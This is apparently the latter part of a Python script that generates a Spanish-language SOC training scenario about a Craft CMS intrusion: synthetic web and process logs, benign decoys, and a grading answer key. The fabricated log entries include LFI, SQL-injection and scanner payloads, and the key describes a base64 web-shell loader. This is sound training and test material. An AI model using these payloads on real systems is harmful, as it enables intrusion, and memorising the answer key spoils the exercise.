# ── Alertas del catálogo sobre SRV-01 (D-4: se mantienen, coherentes) ─
related = {}
# ALERT-02 · LFI: Craft ignora el parámetro, devuelve la home (mismo tamaño)
related["ALERT-02"] = [web(day(0, "10:12:44"), "GET",
                           "/?file=../../../../etc/passwd", 200,
                           "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
                           "106.55.45.162", 24310)]
# ALERT-04 · SQLi: la ruta /login no existe en el portal
related["ALERT-04"] = [web(day(1, "15:40:09"), "GET",
                           "/login?user=admin'%20OR%20'1'='1", 404,
                           "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
                           "198.51.100.23", 3211)]
# ALERT-19 · >200 404 a /admin/* en 5 minutos desde una IP
related["ALERT-19"] = []
t = day(1, "04:02:11")
words = ["login", "config", "backup", "db", "users", "panel", "setup", "install",
         "upload", "files", "settings", "logs", "debug", "api", "old", "test"]
for i in range(206):
    related["ALERT-19"].append(web(t, "GET", f"/admin/{rng.choice(words)}{rng.choice(['', '.php', '.bak', '.zip', '/'])}{'' if rng.random() < 0.6 else rng.randint(1, 99)}",
                                   404, "gobuster/3.6", "198.51.100.88", 3211))
    t += timedelta(seconds=rng.choice([1, 1, 1, 2]))
# ALERT-20 · subida de .php: Craft la rechaza (sin sesión/CSRF -> 400),
# ningún archivo se crea
related["ALERT-20"] = [
    web(day(1, "21:14:50"), "GET", "/", 200, "curl/8.5.0", "203.0.113.201", 24310),
    web(day(1, "21:15:02"), "POST", "/index.php?p=actions/assets/upload", 400,
        "curl/8.5.0", "203.0.113.201", 1544),
    web(day(1, "21:15:09"), "POST", "/index.php?p=actions/assets/upload", 400,
        "curl/8.5.0", "203.0.113.201", 1544)]
# ALERT-21 · sqlmap
related["ALERT-21"] = []
t = day(2, "03:20:31")
for i in range(42):
    related["ALERT-21"].append(web(t, "GET", f"/clientes?id=1{rng.choice(['', '%27', '%20AND%201=1', '%20UNION%20ALL%20SELECT%20NULL--', '%29%20AND%20SLEEP%285%29--'])}",
                                   rng.choice([200, 200, 404, 500]),
                                   "sqlmap/1.7#stable (https://sqlmap.org)",
                                   "185.220.101.12", rng.choice([18877, 3211, 512])))
    t += timedelta(seconds=rng.randint(1, 6))
# ALERT-28 · fuerza bruta SSH: conexiones entrantes a sshd
related["ALERT-28"] = []
t = day(0, "22:03:15")
for i in range(118):
    related["ALERT-28"].append(net(t, SSHD, DAEMON_PID[SSHD], direction="inbound",
                                   dst_ip=SRV_IP, dst_port=22, src_ip="185.220.101.45",
                                   src_port=rng.randint(32768, 60999)))
    t += timedelta(seconds=rng.randint(3, 7))


# ══════════════════════════════════════════════════════════════════════
# IDs: un solo correlativo por orden temporal sobre cadena + ruido
# (el prefijo nunca distingue malicioso de benigno — trampa #16/#17)
# ══════════════════════════════════════════════════════════════════════
allev = [(e["ts"], 0, i, e) for i, e in enumerate(events)] + \
        [(e["ts"], 1, i, e) for i, e in enumerate(noise)]
rng.shuffle(allev)
allev.sort(key=lambda x: x[0])
for n, (_, _, _, e) in enumerate(allev, start=1):
    e["id"] = f"evt-{n:04d}"

# Orden de las claves: id primero, como el resto del proyecto
def _ordered(e):
    first = {"id": e["id"]}
    first.update({k: v for k, v in e.items() if k != "id"})
    return first


events[:] = sorted((_ordered(e) for e in events), key=lambda e: e["id"])
noise[:] = sorted((_ordered(e) for e in noise), key=lambda e: e["id"])
# Re-vincular referencias de la clave a los dicts ordenados
by_id = {e["id"]: e for e in events + noise}


def ids(evs):
    return [e["id"] for e in evs]


def ref(name):
    return chain[name]["id"]


def chain_ids(pred):
    return [e["id"] for e in events if pred(e)]


def has(tech):
    return chain_ids(lambda e: tech in e["attck"])


# ══════════════════════════════════════════════════════════════════════
# CLAVE DE CORRECCIÓN
# ══════════════════════════════════════════════════════════════════════
def sample(lst, n=8):
    return lst[:n]


answer_key = {
    "scenario": "SC-002",
    "verdict": "true_positive",
    "alert_event": ref("alert_sh"),
    "summary": (
        "Explotación de Craft CMS 4.12.8 (CVE-2025-32432) desde internet: "
        "enumeración de asset IDs (D1 03:14), PHP inyectado en la sesión y "
        "ejecutado vía generate-transform (D1 05:41), descarga de "
        "filemanager.php desde GitHub por php-fpm sin proceso hijo, subida de "
        "style.php y wp-22.php y copia renombrada autoload_classmap.php en el "
        "docroot (D2 02:07), operador manual con la web shell controlada por "
        "cookie (D3 13:52, dispara ALERT-08), y persistencia que se "
        "auto-repara: loader en assets/.cache.php (base64 -d, chmod 444) "
        "recreado por un cron de www-data cada 5 minutos (D3 16:33). Todo "
        "como www-data, sin escalada, sin movimiento lateral."),
    "timeline": [
        {"ts": chain["enum_first"]["ts"], "what": "enumeración de asset IDs (240 POST, un solo 302)", "events": [ref("enum_first"), ref("enum_hit")]},
        {"ts": chain["exploit_get"]["ts"], "what": "PHP en el parámetro a de admin/dashboard + POST generate-transform", "events": [ref("exploit_get"), ref("exploit_sess"), ref("exploit_post")]},
        {"ts": chain["github"]["ts"], "what": "php-fpm8.2 descarga filemanager.php de GitHub (3 ciclos)", "events": ids([x for dr in drops for x in dr[3:5]])},
        {"ts": chain["c_get_fm"]["ts"], "what": "subida de style.php, wp-22.php y copia renombrada", "events": [ref("style_create"), ref("wp22_create"), ref("renamed_create")]},
        {"ts": chain["alert_sh"]["ts"], "what": "reconocimiento manual vía style.php (ALERT-08)", "events": ids(recon_sh)},
        {"ts": chain["drop_sh"]["ts"], "what": "loader base64 -> assets/.cache.php, chmod 444, crontab", "events": [ref("drop_sh"), ref("loader_create"), ref("chmod_sh"), ref("cron_sh"), ref("crontab_file")]},
        {"ts": chain["cron_first"]["ts"], "what": "cron de www-data verifica/recrea el loader cada 5 min hasta el corte", "events": [ref("cron_first")]},
    ],
    "attck_coverage": [
        {"id": "T1190", "events": sample(has("T1190"), 6) + [ref("enum_hit")],
         "note": "Solo en el access log (enumeración + explotación) y en la sesión PHP escrita; no hay proceso hijo."},
        {"id": "T1105", "events": has("T1105"),
         "note": "php-fpm8.2 -> raw.githubusercontent.com + FileCreated de filemanager.php; luego subidas por filemanager."},
        {"id": "T1505.003", "events": [ref("filemanager_create"), ref("style_create"), ref("wp22_create"), ref("renamed_create"), ref("loader_create")]},
        {"id": "T1036.005", "events": [ref("renamed_create"), ref("c_get_renamed")],
         "note": "autoload_classmap.php en el docroot con el mismo SHA256 que filemanager.php. El nombre es de Composer; la ubicación no."},
        {"id": "T1059.004", "events": ids(recon_sh) + [ref("drop_sh"), ref("chmod_sh"), ref("cron_sh")]},
        {"id": "T1082", "events": has("T1082")},
        {"id": "T1016", "events": has("T1016")},
        {"id": "T1049", "events": has("T1049"),
         "note": "netstat no existe en Debian 12 (sin hijo); el operador usa ss. Aceptar T1016 si lo argumenta como descubrimiento de red."},
        {"id": "T1057", "events": has("T1057")},
        {"id": "T1033", "events": has("T1033")},
        {"id": "T1027", "events": [ref("drop_sh"), ref("loader_create")]},
        {"id": "T1140", "events": [ref("drop_sh"), ref("drop_b64")]},
        {"id": "T1222.002", "events": [ref("chmod_sh")]},
        {"id": "T1053.003", "events": [ref("cron_sh"), ref("crontab_install"), ref("crontab_file"), ref("cron_first")]},
    ],
    "attck_acceptable_if_argued": [
        {"id": "T1564.001", "why": "el loader es un archivo oculto (.cache.php); válido si cita el evento"},
        {"id": "T1595.003", "why": "la enumeración de asset IDs puede leerse como wordlist scanning; mejor dentro de T1190"},
    ],
    "attck_not_evidenced": [
        {"id": "T1068", "why": "no hay escalada: todo corre como www-data"},
        {"id": "T1548.003", "why": "www-data nunca usa sudo"},
        {"id": "T1003.008", "why": "no se lee /etc/shadow"},
        {"id": "T1041", "why": "la intranet RRHH está en el host, pero no hay evidencia de salida de datos"},
        {"id": "T1095", "why": "no hay reverse shell (/dev/tcp) en esta cadena"},
        {"id": "T1098.004", "why": "no se tocan authorized_keys"},
        {"id": "T1021.004", "why": "no hay movimiento lateral; las sesiones SSH son de IT"},
        {"id": "T1110.001", "why": "la fuerza bruta SSH (ALERT-28) es de otra IP, sin éxito y sin relación con la cadena"},
    ],
    "scope": {
        "hosts": [HOST],
        "accounts": ["www-data"],
        "files": [F_FILEMANAGER, F_RENAMED, F_STYLE, F_WP22, F_LOADER, F_CRONTAB],
        "attacker_ips": ATTACKER_IPS,
        "first_activity": chain["enum_first"]["ts"],
        "alert_ts": ALERT_TS,
        "vulnerable_component": "Craft CMS 4.12.8 (CVE-2025-32432 + CVE-2024-58136)",
        "commonly_missed": [
            {"what": "cron de www-data que recrea el loader cada 5 minutos",
             "why": "se busca el archivo, no lo que lo vuelve a crear",
             "query_that_finds_it": 'DeviceProcessEvents | where DeviceName == "SRV-01" | where InitiatingProcessFileName == "cron" | summarize count() by ProcessCommandLine',
             "consequence": "se borra la shell y reaparece en <= 5 min"},
            {"what": "autoload_classmap.php en el docroot (filemanager renombrado)",
             "why": "nombre legítimo de Composer; el D3 (vendor/composer/) lo hace parecer normal",
             "query_that_finds_it": 'DeviceFileEvents | where FileName endswith ".php" | where FolderPath startswith "/var/www/craft/web/" | join kind=inner (DeviceFileEvents | where FileName == "filemanager.php") on SHA256',
             "consequence": "la shell sobrevive a la limpieza"},
            {"what": "acceso inicial en D1, dos días antes de la alerta",
             "why": "la alerta es de D3 y no se mira hacia atrás",
             "query_that_finds_it": '_Im_WebSession | where Url contains "generate-transform" | summarize count() by SrcIpAddr, HttpStatusCode',
             "consequence": "línea temporal y alcance subestimados"},
            {"what": "5 IPs, no 1",
             "why": "se bloquea la IP del operador de la alerta",
             "query_that_finds_it": '_Im_WebSession | where Url contains "style.php" or Url contains "filemanager.php" or Url contains "autoload_classmap.php" or Url contains "wp-22.php" | summarize count() by SrcIpAddr',
             "consequence": "el atacante sigue entrando por otra IP (la de enumeración no tocó los .php: se encuentra por la de generate-transform)"},
            {"what": "la descarga desde GitHub no lanzó ningún proceso",
             "why": "se buscan solo hijos de php-fpm8.2",
             "query_that_finds_it": 'DeviceNetworkEvents | where InitiatingProcessFileName == "php-fpm8.2" | summarize count() by RemoteUrl',
             "consequence": "no se explica cómo llegó la primera shell"},
            {"what": "parchear != limpiar",
             "why": "se cierra con 'actualizar Craft'",
             "query_that_finds_it": "n/a, es criterio (SensePost, textual: actualizar no elimina los archivos)",
             "consequence": "los archivos maliciosos y el cron quedan"},
        ],
    },
    "decoys": [
        {"id": "D1", "events": sample(ids(decoys["D1"]), 10), "count": len(decoys["D1"]),
         "what": "php-fpm8.2 -> sh -c \"/usr/sbin/sendmail -t -i\" -> sendmail",
         "lesson": "Padre web e hijo shell no alcanzan como veredicto: mail() de PHP usa popen (R-22). Cada uno sigue a un POST de licencia desde la red interna. Hay que leer el cmdline."},
        {"id": "D2", "events": sample(ids(decoys["D2"]), 10), "count": len(decoys["D2"]),
         "what": "cron -> sh -c \"php /var/www/craft/craft queue/run\" cada 10 min (www-data)",
         "lesson": "La frecuencia no distingue: la persistencia también es periódica. Distingue el contenido (base64, .php en el docroot)."},
        {"id": "D3", "events": ids(decoys["D3"]),
         "what": "vendor/composer/autoload_classmap.php escrito por composer (deploy, martes)",
         "lesson": "Mismo nombre no es lo mismo: ruta, proceso, usuario y hash distintos. Se pivotea por hash, no por nombre."},
        {"id": "D4", "events": sample(ids(decoys["D4"]), 10), "count": len(decoys["D4"]),
         "what": "certbot -> acme-v02.api.letsencrypt.org, apt -> deb.debian.org",
         "lesson": "Saliente no es C2. Y al revés: GitHub es reputado y aun así fue el vector de descarga."},
        {"id": "D5", "events": sample(ids(decoys["D5"]), 10), "count": len(decoys["D5"]),
         "what": "sesiones SSH de IT (deploy desde 172.16.20.14): tail, systemctl, journalctl, git, composer",
         "lesson": "El linaje importa: bash de una sesión SSH interna en horario laboral no es php-fpm lanzando sh."},
        {"id": "D6", "events": sample(ids(decoys["D6"]), 10), "count": len(decoys["D6"]),
         "what": "escáneres de internet: 404 a /wp-login.php, /.env, /.git/config, etc.",
         "lesson": "Ruido de fondo de cualquier web pública: verdadero positivo sin impacto, no escala."},
    ],
    "related_alerts": {
        "note": "Decisión D-4: las otras alertas del catálogo sobre SRV-01 se mantienen y son coherentes con el dataset. Ninguna es parte de la cadena. Atribuirlas a la intrusión sin evidencia resta en rigor (dimensión 7); usarlas como triage de contexto está bien.",
        "ALERT-02": {"events": ids(related["ALERT-02"]), "verdict": "TP sin impacto (LFI intentado; Craft ignora el parámetro, respuesta del tamaño de la home)"},
        "ALERT-04": {"events": ids(related["ALERT-04"]), "verdict": "TP sin impacto (SQLi a una ruta inexistente, 404)"},
        "ALERT-19": {"events": sample(ids(related["ALERT-19"]), 5), "count": len(related["ALERT-19"]), "verdict": "TP sin impacto (gobuster, todo 404). Parecido a la enumeración de la cadena, pero sin ningún 302: ahí está la diferencia."},
        "ALERT-20": {"events": ids(related["ALERT-20"]), "verdict": "TP sin impacto (subida rechazada con 400, ningún FileCreated). NO es el vector: el vector fue generate-transform + filemanager."},
        "ALERT-21": {"events": sample(ids(related["ALERT-21"]), 5), "count": len(related["ALERT-21"]), "verdict": "TP sin impacto (sqlmap; sin procesos ni archivos asociados)"},
        "ALERT-28": {"events": sample(ids(related["ALERT-28"]), 5), "count": len(related["ALERT-28"]), "verdict": "TP sin impacto aparente (conexiones a :22 desde un nodo Tor; sin sesión bash de esa IP). No hay logs de autenticación en el dataset: 'sin éxito' es inferencia, decirlo así."},
    },
    "expected_decisions": {
        "containment": {
            "correct": [
                "preservar evidencia antes de borrar (copias de los .php, crontab, access log)",
                "quitar la línea del cron de www-data (crontab -r -u www-data o editarlo) ANTES de borrar el loader",
                "eliminar filemanager.php, autoload_classmap.php (del docroot), style.php, wp-22.php y assets/.cache.php",
                "bloquear las 5 IPs en el WAF / perímetro (sabiendo que no alcanza)",
                "parchear Craft a 4.14.15+ / 5.6.17+ (cierra la puerta, no limpia la casa)",
                "rotar secretos que www-data pudo leer (.env de Craft: DB, security key)",
            ],
            "wrong_alone": [
                "solo borrar la shell (cron la recrea en <= 5 min)",
                "solo bloquear la IP de la alerta (son 5)",
                "solo parchear (SensePost: actualizar no elimina los archivos)",
            ],
            "needs_authority": [
                "aislar SRV-01",
            ],
            "needs_authority_note": (
                "R-32: el botón 'contener' del EDR aísla el host. En SRV-01 eso tira el "
                "portal público de clientes y la intranet de RRHH: es una decisión de "
                "negocio, no de un L2. Aislarlo sin escalar NO es el acierto automático "
                "que la UI podría sugerir; proponerlo a IR/negocio con el costo explícito "
                "sí lo es. Si el alumno aisló sin escalar, señalarlo en dimensión de "
                "contención aunque técnicamente frene al atacante."),
        },
        "escalation": {
            "decision": "escalate",
            "triggers": ["persistence_critical_asset", "beyond_authority"],
            "acceptable_extra": [
                {"trigger": "active_adversary",
                 "note": "Defendible como agravante: el segundo operador volvió ~2,5 h DESPUÉS de la alerta e instaló la persistencia. Al corte del dataset solo corre el cron (automático), así que como trigger único es débil."},
            ],
            "not_valid_justifications": [
                "high_severity_alert (es Crítica)",
                "multiple_hosts (es un solo host)",
                "exfiltración de RRHH (no evidenciada)",
                "privileged_credentials (www-data no es privilegiada; root no se tocó)",
            ],
            "why": "Un solo host, sin credenciales privilegiadas ni exfiltración: lo que obliga a escalar es la persistencia en un activo crítico expuesto a internet y que la contención correcta (aislar o bajar el portal) excede la autoridad de un L2.",
        },
    },
    "handoff": {
        "required_sections": ["why_escalates", "current_state", "already_done",
                              "not_done", "access", "contact"],
        "must_mention": ["el cron sigue activo (o fue quitado) al momento del handoff",
                         "las 5 IPs y que la de enumeración no tocó los .php",
                         "que la descarga inicial no dejó proceso hijo",
                         "gap: no hay logs de autenticación ni de borrado de archivos"],
    },
    "telemetry_limitations": [
        "R-17: no hay file_delete ni file_rename. Los ciclos de dejar/borrar filemanager.php (SensePost) se ven como 3 FileCreated con el mismo hash; el renombrado es un FileCreated del nombre nuevo con el mismo hash.",
        "No hay logs de autenticación (auth.log) en el dataset: ALERT-28 no se puede cerrar como 'sin éxito' con evidencia, solo por ausencia de sesión.",
        "El contenido de los .php y de la sesión PHP no está en la telemetría (SensePost tampoco lo logueó).",
        "Web shell controlada por cookie: el comando nunca aparece en el access log; se correlaciona por tiempo con DeviceProcessEvents.",
    ],
    "adaptations": [
        "Línea temporal comprimida de SensePost (10-14 feb) a D1-D3.",
        "Cron de persistencia cada 5 min (Microsoft documenta 1 min) y worker de cola cada 10 min, por volumen (R-16).",
        "dash ejecuta el último comando de sh -c con exec, sin fork: un comando simple se ve como un solo evento sh con la línea completa (cadena y ruido por igual); solo pipelines y subshells muestran hijos.",
        "Ruta assets/.cache.php, chmod 444, y el registro del cron vía crontab (Microsoft usó el panel de hosting) son decisiones de diseño.",
        "netstat ausente en Debian 12 -> el operador usa ss: diseño, no fuente.",
        "Contenido del loader: one-liner eval(base64_decode($_COOKIE[...])) representativo del patrón de Microsoft, no la muestra real.",
    ],
    "debrief_takeaways": [
        {"source": "SensePost / Orange Cyberdefense", "points": [
            "Enumeración de asset IDs con generate-transform: 404 = inválido, 302 = válido",
            "PHP en el parámetro a de admin/dashboard, ejecutado vía la sesión",
            "filemanager.php renombrado a autoload_classmap.php con el mismo SHA-256",
            "Actualizar Craft no elimina los archivos maliciosos"]},
        {"source": "Microsoft Defender Security Research", "points": [
            "php-fpm lanzando sh es la señal; el contenido del cmdline decide",
            "echo <b64> | base64 -d > archivo.php",
            "Cron que recrea el loader si se borra + permisos restrictivos"]},
        {"source": "Unit 42", "points": [
            "Reconocimiento Linux textual: uname -a, cat /etc/hosts, ps -ef, last, df"]},
    ],
}


# ── Escritura ─────────────────────────────────────────────────────────

def dump(path, data, header):
    with open(path, "w", encoding="utf-8") as f:
        f.write(header)
        yaml.safe_dump(data, f, sort_keys=False, allow_unicode=True,
                       default_flow_style=False, width=1000)


dump(HERE / "events.yaml", events, """# SC-002 — eventos de la cadena de ataque
#
# 🔒 ARCHIVO AISLADO (SPEC §4.2 / scenarios/ISOLATION.md)
# Solo lo lee el motor de queries. El orquestador NO puede abrirlo:
# los campos `attck` y `chain_step` son la clave de corrección.
#
# Generado por generate.py (semilla fija). No editar a mano.

""")

dump(HERE / "noise.yaml", noise, """# SC-002 — ruido benigno (con señuelos)
#
# 🔒 ARCHIVO AISLADO (SPEC §4.2)
# El marcador `noise: true` revelaría qué es benigno. Solo lo lee el motor.
#
# Generado por generate.py (semilla fija). No editar a mano.

""")

dump(HERE / "answer-key.yaml", answer_key, """# SC-002 — clave de corrección
#
# 🔒 ARCHIVO AISLADO (SPEC §4.2 / scenarios/ISOLATION.md)
# Solo lo lee el subagente evaluador (agents/evaluator.md). Ni el motor ni
# el orquestador. Generado por generate.py junto con el dataset para que
# los evt-ids nunca se desincronicen. No editar a mano.

""")

if __name__ == "__main__":
    total = len(events) + len(noise)
    print(f"  events.yaml : {len(events):>5} eventos de la cadena")
    print(f"  noise.yaml  : {len(noise):>5} eventos benignos")
    print(f"  ratio       : {len(events) / total * 100:.1f}% malicioso de {total} totales")
